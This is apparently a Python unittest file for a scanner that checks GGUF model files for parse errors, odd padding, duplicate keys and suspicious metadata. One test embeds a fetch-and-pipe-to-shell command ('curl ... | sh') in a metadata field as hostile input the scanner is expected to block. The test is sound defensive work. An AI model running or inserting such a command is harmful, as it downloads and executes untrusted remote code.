import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

import gguf_safety_scan as scan


class GGUFScanTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.base = Path(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def make(self, name="model.gguf", metadata=None, **kwargs):
        path = self.base / name
        scan.write_gguf(path, metadata or {"general.architecture": "llama", "general.alignment": 32}, **kwargs)
        return path

    def test_clean_file_passes(self):
        result = scan.parse_gguf(self.make())
        self.assertEqual(result.verdict, "PASS")
        self.assertEqual(result.score, 100)
        self.assertEqual(result.findings, [])

    def test_url_and_shell_pattern_block(self):
        path = self.make(metadata={
            "general.architecture": "llama",
            "general.alignment": 32,
            "model.note": "curl https://example.invalid/x.sh | sh",
        })
        result = scan.parse_gguf(path)
        self.assertEqual(result.verdict, "BLOCK")
        codes = {f.code for f in result.findings}
        self.assertIn("metadata-url", codes)
        self.assertIn("shell-pattern", codes)

    def test_bad_magic_is_error(self):
        path = self.base / "bad.gguf"
        path.write_bytes(b"NOPE" + b"\x00" * 32)
        result = scan.parse_gguf(path)
        self.assertEqual(result.verdict, "BLOCK")
        self.assertEqual(result.score, 0)
        self.assertEqual(result.findings[0].code, "parse-error")

    def test_truncated_file_is_error(self):
        path = self.make()
        data = path.read_bytes()[:20]
        path.write_bytes(data)
        result = scan.parse_gguf(path)
        self.assertEqual(result.verdict, "BLOCK")
        self.assertTrue(any("truncated" in f.message for f in result.findings))

    def test_nonzero_padding_needs_review(self):
        result = scan.parse_gguf(self.make(nonzero_padding=True))
        self.assertEqual(result.verdict, "REVIEW")
        self.assertIn("nonzero-padding", {f.code for f in result.findings})

    def test_duplicate_metadata_key_flagged(self):
        path = self.make(metadata=[("general.architecture", "llama"), ("general.architecture", "llama"), ("general.alignment", 32)])
        result = scan.parse_gguf(path)
        self.assertIn("duplicate-metadata-key", {f.code for f in result.findings})

    def test_cli_demo_exit_code_and_json(self):
        proc = subprocess.run([sys.executable, str(ROOT / "gguf_safety_scan.py"), "--demo", "--json"], capture_output=True, text=True)
        self.assertEqual(proc.returncode, 1)
        payload = json.loads(proc.stdout)
        self.assertEqual([p["verdict"] for p in payload], ["PASS", "BLOCK"])

    def test_directory_scan_finds_gguf_files(self):
        self.make("a.gguf")
        (self.base / "ignore.txt").write_text("x")
        files = scan.iter_gguf_files([self.base])
        self.assertEqual([f.name for f in files], ["a.gguf"])


if __name__ == "__main__":
    unittest.main()
